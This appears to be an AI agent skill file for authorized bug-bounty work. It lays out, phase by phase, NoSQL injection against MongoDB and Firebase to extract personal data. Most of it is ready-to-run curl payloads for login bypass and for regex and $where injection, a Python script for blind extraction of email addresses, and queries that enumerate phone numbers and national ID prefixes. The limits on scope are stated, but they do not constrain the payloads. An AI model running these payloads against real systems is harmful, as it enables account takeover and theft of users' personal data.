---
name: nosql-pii
description: "Invoke this skill when the target likely uses MongoDB, CouchDB, Firebase Realtime Database, or another NoSQL database and the task is extracting PII via NoSQL injection: MongoDB operator injection ($gt, $ne, $where, $regex) to bypass authentication and enumerate user collections, authentication bypass to login as any user and access their data, regex injection to enumerate all phone numbers or emails matching a pattern, and blind NoSQL injection to extract PII field values character by character. Bug bounty and authorized engagement use only."
---

# NoSQL Injection for PII Extraction

Under an **authorized** engagement, exploit NoSQL injection vulnerabilities to extract user PII from MongoDB and other NoSQL databases. NoSQL injection often allows authentication bypass (login as any user), data enumeration (list all user records), and field extraction (dump phone numbers, emails, ID card numbers). These vulnerabilities are frequently found in login forms, search endpoints, and filter parameters. Prove with one confirming record — do not dump entire user collections.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Testing operator injection on login/search endpoints with crafted payloads | Dumping entire user collections or extracting real user datasets |
| Proving authentication bypass with a payload that grants access | Using gained access to enumerate all real user accounts |
| Demonstrating one record of PII exposure via regex injection | Running automated enumeration of real user phone/email databases |

## Phase 1: Identify NoSQL injection points

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Signs of MongoDB in use:
# - ObjectId format in responses: "5f43a1b2c3d4e5f6a7b8c9d0"
# - Error messages: "MongoServerError", "CastError", "BSONTypeError"
# - Response headers: X-Powered-By: Express (Node.js + MongoDB common combo)
# - Stack traces revealing mongoose/mongodb

# Test JSON body injection points
# Target: login endpoint
curl -s -X POST "${TARGET}/api/auth/login" \
    -H "Content-Type: application/json" \
    -d '{"username": "admin", "password": {"$gt": ""}}' | jq .
# If logged in as admin → NoSQL auth bypass (Critical)

# Test with $ne (not equal)
curl -s -X POST "${TARGET}/api/auth/login" \
    -H "Content-Type: application/json" \
    -d '{"username": "admin", "password": {"$ne": "wrong_password"}}' | jq .

# Test with $exists
curl -s -X POST "${TARGET}/api/auth/login" \
    -H "Content-Type: application/json" \
    -d '{"username": {"$exists": true}, "password": {"$exists": true}}' | jq .

# URL-encoded form injection (application/x-www-form-urlencoded)
curl -s -X POST "${TARGET}/api/auth/login" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "username=admin&password[$gt]=&remember=true" | jq .

curl -s -X POST "${TARGET}/api/auth/login" \
    -d "username[$ne]=invalid&password[$ne]=invalid" | jq .
```

## Phase 2: Authentication bypass operators

```bash
TARGET="https://target.example.com"

# Full operator list for authentication bypass
OPERATORS=(
    '{"$gt": ""}'           # greater than empty string = any value
    '{"$ne": "x"}'          # not equal = any value except x
    '{"$exists": true}'     # field exists
    '{"$gte": ""}'          # greater than or equal
    '{"$lt": "z"}'          # less than
    '{"$in": ["a","b","c",""]}'  # in array
    '{"$regex": ".*"}'      # matches any string
    '{"$where": "1==1"}'    # JavaScript injection (if $where enabled)
)

for op in "${OPERATORS[@]}"; do
    echo "Testing password: $op"
    response=$(curl -s -X POST "${TARGET}/api/auth/login" \
        -H "Content-Type: application/json" \
        -d "{\"username\": \"admin\", \"password\": ${op}}")
    
    # Check for successful login indicators
    if echo "$response" | jq -e '.token // .access_token // .session // .user' > /dev/null 2>&1; then
        echo "AUTH BYPASS CONFIRMED with: $op"
        echo "$response" | jq '{token: .token, user: .user}'
        break
    fi
done
```

## Phase 3: Regex injection for PII enumeration

Use regex operators to enumerate user data pattern by pattern:

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# If a search/filter endpoint uses MongoDB query directly:
# /api/users?phone=<input> → db.users.find({phone: input})

# Inject regex to find all phone numbers matching a pattern
# International format
curl -s "${TARGET}/api/users?phone={\"\$regex\":\"^\\\\+\"}" \
    -H "Cookie: session=${SESSION}" | jq '.[].phone' 2>/dev/null

# Find users with @gmail.com email
curl -s "${TARGET}/api/search?email={\"\$regex\":\".*@gmail\\.com\$\"}" \
    -H "Cookie: session=${SESSION}" | jq '.[].email' 2>/dev/null

# Find users with specific national ID prefix (province code)
curl -s "${TARGET}/api/search?id_card={\"\$regex\":\"^110\"}" \
    -H "Cookie: session=${SESSION}" | jq '.[].id_card' 2>/dev/null

# In JSON body
curl -s -X POST "${TARGET}/api/users/search" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"email": {"$regex": ".*", "$options": "i"}}' | jq '.[0]'

# Targeted regex for proving specific PII type exposure
curl -s -X POST "${TARGET}/api/users/search" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"phone": {"$regex": "^1[3-9]", "$options": ""}}' | jq '.[0].phone'
```

## Phase 4: Blind NoSQL injection — extract PII character by character

When the endpoint doesn't return data directly but behaves differently on match:

```python
#!/usr/bin/env python3
# Save as /tmp/blind_nosql.py and run: python3 /tmp/blind_nosql.py

import requests, string, time

TARGET = "https://target.example.com"
SESSION = "<your-session-cookie>"
ENDPOINT = "/api/users/check"  # endpoint that returns true/false or 200/404

def check_regex(pattern):
    """Returns True if the pattern matches a user record"""
    response = requests.post(
        f"{TARGET}{ENDPOINT}",
        json={"email": {"$regex": pattern, "$options": "i"}},
        cookies={"session": SESSION},
        timeout=10
    )
    # Adjust success condition based on endpoint behavior
    return response.status_code == 200 and "found" in response.text.lower()

def extract_field_value(field_prefix="", charset=None):
    """Extract a field value character by character using blind injection"""
    if charset is None:
        charset = string.ascii_lowercase + string.digits + "@._+-"
    
    value = field_prefix
    for _ in range(50):  # max 50 characters
        found_char = False
        for char in charset:
            test_pattern = f"^{re.escape(value + char)}"
            if check_regex(test_pattern):
                value += char
                print(f"Found so far: {value}")
                found_char = True
                break
        if not found_char:
            break
    return value

import re
# Extract first email address in the database
print("Attempting blind extraction of email...")
# First find the domain
for domain in ["gmail.com", "yahoo.com", "hotmail.com", "outlook.com"]:
    if check_regex(f".*@{domain}$"):
        print(f"Found user with @{domain}")
        # Now extract username part
        username = extract_field_value("", string.ascii_lowercase + string.digits + "._+-")
        print(f"Extracted email: {username}@{domain}")
        break
```

## Phase 5: $where JavaScript injection

If the MongoDB server allows $where:

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# $where with sleep — blind injection via timing
curl -s -X POST "${TARGET}/api/users/search" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"$where": "sleep(3000) || true"}' \
    -w "\nTime: %{time_total}s\n"
# If response takes ~3 seconds → $where injection confirmed

# $where to extract data
curl -s -X POST "${TARGET}/api/users/search" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"$where": "this.role == \"admin\""}' | jq '.[0]'

# Extract via tojson (returns all fields including hidden ones)
curl -s -X POST "${TARGET}/api/users/search" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"$where": "1==1"}' | jq '.[0] | {phone, email, id_card, address}'
```

## Phase 6: Array operator injection for horizontal escalation

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# If the endpoint filters by user ID using $in:
# Normal: db.orders.find({user_id: {$in: [current_user_id]}})
# Injected: db.orders.find({user_id: {$in: [current_user_id, any_other_id]}})

A_ID="<your-account-id>"
B_ID="<other-account-id>"

# Test $in injection in URL parameter
curl -s "${TARGET}/api/orders?user_id[\$in][]=${A_ID}&user_id[\$in][]=${B_ID}" \
    -H "Cookie: session=${SESSION}" | jq '.[].user_id'

# In JSON body
curl -s -X POST "${TARGET}/api/orders/list" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d "{\"user_id\": {\"\$in\": [\"${A_ID}\", \"${B_ID}\"]}}" | jq '.[].user'
```

## Phase 7: Firebase Realtime Database injection

```bash
# Firebase REST API — test unauthenticated access and injection
FIREBASE_URL="https://<project-id>-default-rtdb.firebaseio.com"

# orderBy + equalTo injection
curl -s "${FIREBASE_URL}/users.json?orderBy=\"email\"&equalTo=\"test@example.com\"" | jq .

# startAt / endAt enumeration
curl -s "${FIREBASE_URL}/users.json?orderBy=\"phone\"&startAt=\"+1\"&limitToFirst=5" | jq .

# Shallow listing (reveals structure without data)
curl -s "${FIREBASE_URL}/users.json?shallow=true" | jq .

# If shallow returns keys: enumerate each key
curl -s "${FIREBASE_URL}/users/<key>.json" | jq .
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl | Operator injection, regex injection | Always available |
| python3 | Blind NoSQL injection automation | Always available |
| nuclei | NoSQL injection templates | `nuclei -t vulnerabilities/nosqli/` |
| ffuf | Parameter fuzzing for injection points | Available in image |

## Completion self-check

- [ ] Login endpoint was tested with all MongoDB operator payloads ($gt, $ne, $exists, $regex).
- [ ] Authentication bypass was confirmed or ruled out for all authentication endpoints.
- [ ] Search/filter endpoints were tested for regex injection ($regex operator).
- [ ] $where JavaScript injection was tested with a timing payload.
- [ ] Array operator injection ($in) was tested on endpoints that filter by user ID.
- [ ] Firebase Realtime Database was tested for unauthenticated access and query injection.
- [ ] Blind extraction was performed only to prove the vulnerability mechanism exists.
- [ ] Evidence includes the injection payload, the endpoint, and one masked confirming record.
